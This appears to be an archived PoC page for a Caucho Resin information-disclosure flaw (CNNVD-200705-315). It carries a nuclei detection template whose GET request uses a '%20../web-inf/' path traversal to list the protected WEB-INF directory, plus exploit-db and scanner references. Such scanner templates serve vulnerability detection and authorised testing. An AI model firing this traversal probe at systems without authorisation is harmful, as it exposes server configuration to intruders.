---
title: 'resin-cnnvd-200705-315: Caucho Resin Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: caucho
product: Caucho Resin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/resin-cnnvd-200705-315.yaml
biupoc_url: https://poc.biu.life/ti/dKjuOT4F4vdFXR97svpLw1KbUXRLreh6aRD43vVMAqKk3qzhJ6dtDimMYnp8VEQ7QTvLnNdUzTb9leeXF6pAPpJkr92pa1nYIPCdiAMvb14p
references:
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNNVD-200705-315.yaml
- https://www.exploit-db.com/exploits/27888
- https://www.tenable.com/plugins/nessus/11930
- https://exchange.xforce.ibmcloud.com/vulnerabilities/34301
- https://www.cvedetails.com/product/993/Caucho-Technology-Resin.html?vendor_id=576
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
- https://www.exploit-db.com/exploits/30038
- https://exchange.xforce.ibmcloud.com/vulnerabilities/26494
- https://www.exploit-db.com/exploits/23671
- https://www.exploit-db.com/exploits/20429
- https://www.exploit-db.com/exploits/26073
- https://www.exploit-db.com/exploits/20635
- https://github.com/zhibx/fscan-Intranet
- https://github.com/dudek-marcin/Poc-Exp/blob/main/README.md
---

# resin-cnnvd-200705-315: Caucho Resin Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dKjuOT4F4vdFXR97svpLw1KbUXRLreh6aRD43vVMAqKk3qzhJ6dtDimMYnp8VEQ7QTvLnNdUzTb9leeXF6pAPpJkr92pa1nYIPCdiAMvb14p) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Caucho Resin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sensitive info disclosed in Caucho Resin.

## PoC

```yaml
id: resin-cnnvd-200705-315

info:
  name: Caucho Resin Information Disclosure
  author: princechaddha
  severity: high
  description: Sensitive info disclosed in Caucho Resin.
  reference:
    - http://www.cnnvd.org.cn/web/xxk/ldxqById.tag?CNNVD=CNNVD-200705-315
  metadata:
    max-request: 1
  tags: resin,caucho,lfr,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/%20../web-inf/"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "/ ../web-inf/"
          - "Directory of /"
        condition: and
        part: body
# digest: 4b0a00483046022100bc9c0db234b9ac4de8b8bbae41e480050176ff07fecbfb8fe3a43c1760505fb1022100b142a797f9bd6cc7cf8c0a56a1a9a952f74e8c509e36549314a9ee0b81ac11f5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_resin-cnnvd-200705-315-caucho-resin-information-disclosure.yaml`](../../pocs/2025/2025_resin-cnnvd-200705-315-caucho-resin-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/resin-cnnvd-200705-315.yaml
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNNVD-200705-315.yaml
- https://www.exploit-db.com/exploits/27888
- https://www.tenable.com/plugins/nessus/11930
- https://exchange.xforce.ibmcloud.com/vulnerabilities/34301
- https://www.cvedetails.com/product/993/Caucho-Technology-Resin.html?vendor_id=576
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
- https://www.exploit-db.com/exploits/30038
- https://exchange.xforce.ibmcloud.com/vulnerabilities/26494
- https://www.exploit-db.com/exploits/23671
- https://www.exploit-db.com/exploits/20429
- https://www.exploit-db.com/exploits/26073
- https://www.exploit-db.com/exploits/20635
- https://github.com/zhibx/fscan-Intranet
- https://github.com/dudek-marcin/Poc-Exp/blob/main/README.md
